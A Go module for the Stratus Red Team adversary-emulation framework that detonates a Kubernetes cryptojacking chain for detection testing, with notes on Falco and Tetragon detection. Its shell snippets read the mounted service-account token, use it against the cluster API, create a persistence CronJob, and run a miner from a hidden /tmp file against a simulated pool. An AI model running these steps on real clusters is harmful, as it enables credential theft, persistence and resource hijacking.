package kubernetes

import (
	"context"
	_ "embed"
	"errors"
	"os"

	"github.com/aws/smithy-go/ptr"
	"github.com/datadog/stratus-red-team/v2/pkg/stratus"
	"github.com/datadog/stratus-red-team/v2/pkg/stratus/log"
	v1 "k8s.io/api/core/v1"
	apierrors "k8s.io/apimachinery/pkg/api/errors"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
)

//go:embed main.tf
var tf []byte

const (
	techniqueID = "cryptojacking-persistent"
	stepEnvVar  = "STRATUS_CHAIN_STEP"

	cronJobName    = "stratus-miner-cron"
	containerImage = "stratus-cj:local"
)

func init() {
	stratus.GetRegistry().RegisterAttackTechnique(&stratus.AttackTechnique{
		ID:           techniqueID,
		FriendlyName: "Persistent cryptojacking chain: token theft -> CronJob persistence -> resource hijacking",
		Platform:     stratus.Kubernetes,
		IsIdempotent: false,

		Description: `
Łańcuch trwałego cryptojackingu.

T1552.001 Credentials In Files: odczyt tokenu ServiceAccount i zapytanie do API.
T1053.007 Container Orchestration Job: utworzenie CronJoba tym tokenem.
T1496 Resource Hijacking: cjminer uruchomiony z /tmp łączy się z pulą
  (Stratum), próbuje otworzyć /dev/cpu/*/msr i liczy hashe.

Krok wybiera zmienna STRATUS_CHAIN_STEP: token | cronjob | mine | all.

Warm-up: namespace, Role z uprawnieniem do CronJobów dla SA default,
mining-pool-sim na porcie 3333.

https://attack.mitre.org/techniques/T1552/001/
https://attack.mitre.org/techniques/T1053/007/
https://attack.mitre.org/techniques/T1496/
`,

		Detection: `
T1552.001: open/openat tokenu SA (Falco, Tetragon; enforce: Override -EACCES).
T1053.007: Falco k8s_audit (create cronjobs) -> Talon kubernetes:deleteresource.
T1496: exec z /tmp, connect do puli, próba otwarcia MSR po connect
  (Tetragon: korelacja stanowa -> Sigkill przed obliczeniami).
`,

		PrerequisitesTerraformCode: tf,
		Detonate:                   detonate,
		Revert:                     revert,
	})
}

func detonate(
	params map[string]string,
	providers stratus.CloudProviders,
) error {
	client := providers.K8s().GetClient()
	namespace := params["namespace"]
	correlationID := providers.K8s().UniqueCorrelationId.String()
	ctx := context.Background()

	step := resolveStep(os.Getenv(stepEnvVar))

	podSpec := buildPodSpec(namespace, correlationID, step)

	providers.K8s().ApplyPodConfig(techniqueID, podSpec)

	log.Println(
		"Detonating cryptojacking-persistent chain (step=" +
			step + ") in namespace " + namespace,
	)

	_, err := client.CoreV1().Pods(namespace).Create(
		ctx,
		podSpec,
		metav1.CreateOptions{},
	)
	if err != nil {
		return errors.New("unable to create pod: " + err.Error())
	}

	log.Println("Pod " + podSpec.Name + " created")
	log.Println("Using prebuilt image: " + containerImage)

	return nil
}

func revert(
	params map[string]string,
	providers stratus.CloudProviders,
) error {
	client := providers.K8s().GetClient()
	namespace := params["namespace"]
	ctx := context.Background()

	grace := metav1.DeleteOptions{
		GracePeriodSeconds: ptr.Int64(0),
	}

	log.Println("Reverting cryptojacking-persistent scenario")

	if err := client.CoreV1().Pods(namespace).Delete(
		ctx,
		techniqueID,
		grace,
	); err != nil {
		if !apierrors.IsNotFound(err) {
			log.Println("unable to delete pod: " + err.Error())
		}
	}

	if err := client.BatchV1().CronJobs(namespace).Delete(
		ctx,
		cronJobName,
		metav1.DeleteOptions{},
	); err != nil {
		if !apierrors.IsNotFound(err) {
			log.Println("unable to delete cronjob: " + err.Error())
		}
	}

	return nil
}

func buildPodSpec(
	namespace string,
	correlationID string,
	step string,
) *v1.Pod {
	return &v1.Pod{
		ObjectMeta: metav1.ObjectMeta{
			Name:      techniqueID,
			Namespace: namespace,
			Labels: map[string]string{
				"datadoghq.com/stratus-red-team":                "true",
				"datadoghq.com/stratus-red-team-correlation-id": correlationID,
				"datadoghq.com/stratus-red-team-stage":          "detonation",
			},
		},

		Spec: v1.PodSpec{
			NodeName: "master",

			RestartPolicy: v1.RestartPolicyNever,

			Containers: []v1.Container{
				{
					Name:  "alpine",
					Image: containerImage,

					ImagePullPolicy: v1.PullNever,

					Command: []string{"sh", "-c"},
					Args:    []string{buildScript(step)},
				},
			},
		},
	}
}

func resolveStep(raw string) string {
	switch raw {
	case "token", "cronjob", "mine", "all":
		return raw
	default:
		return "all"
	}
}

func buildScript(step string) string {
	phases := map[string]string{
		"token":   tokenSnippet,
		"cronjob": cronjobSnippet,
		"mine":    mineSnippet,
	}

	order := []string{"token", "cronjob", "mine"}

	var selected []string

	if step == "" || step == "all" {
		for _, key := range order {
			selected = append(selected, phases[key])
		}
	} else if snippet, ok := phases[step]; ok {
		selected = []string{snippet}
	} else {
		for _, key := range order {
			selected = append(selected, phases[key])
		}
	}

	script := "echo '[*] stratus cryptojacking-persistent chain (step=" +
		step + ")'\n"

	script += "sleep 8s\n"

	for _, phase := range selected {
		script += "(\n" + phase +
			"\n) || echo '[!] phase completed with an error; continuing'\n"
	}

	return script
}

// T1552.001
const tokenSnippet = `
echo '--- T1552.001 Credentials In Files ---'

TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
NAMESPACE=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null || echo default)

echo "token length: ${#TOKEN}"
echo "namespace: ${NAMESPACE}"

curl -sk \
  -H "Authorization: Bearer ${TOKEN}" \
  "https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT_HTTPS:-443}/api" \
  -o /dev/null -w 'api_status=%{http_code}\n' 2>/dev/null || true
`

// T1053.007
const cronjobSnippet = `
echo '--- T1053.007 Container Orchestration Job ---'

TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
NAMESPACE=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null || echo default)

printf '%s' \
  '{"apiVersion":"batch/v1","kind":"CronJob",' \
  '"metadata":{"name":"stratus-miner-cron","labels":{"stratus":"true"}},' \
  '"spec":{"schedule":"* * * * *","jobTemplate":{"spec":{"template":{"spec":{' \
  '"restartPolicy":"OnFailure","containers":[{"name":"miner","image":"alpine:3.20",' \
  '"command":["sh","-c","echo miner-stub; sleep 30"]}]}}}}}}' \
  > /tmp/cron.json

curl -sk -X POST \
  -H "Authorization: Bearer ${TOKEN}" \
  -H "Content-Type: application/json" \
  -d @/tmp/cron.json \
  "https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT_HTTPS:-443}/apis/batch/v1/namespaces/${NAMESPACE}/cronjobs" \
  -o /dev/null -w 'cronjob_create=%{http_code}\n' 2>/dev/null || true
`

// T1496
const mineSnippet = `
echo '--- T1496 Resource Hijacking ---'
cp /usr/local/bin/cjminer /tmp/.cjminer
chmod +x /tmp/.cjminer
/tmp/.cjminer --mode=miner --pool=mining-pool-sim:3333 --user=stratus.worker --duration=90s
`
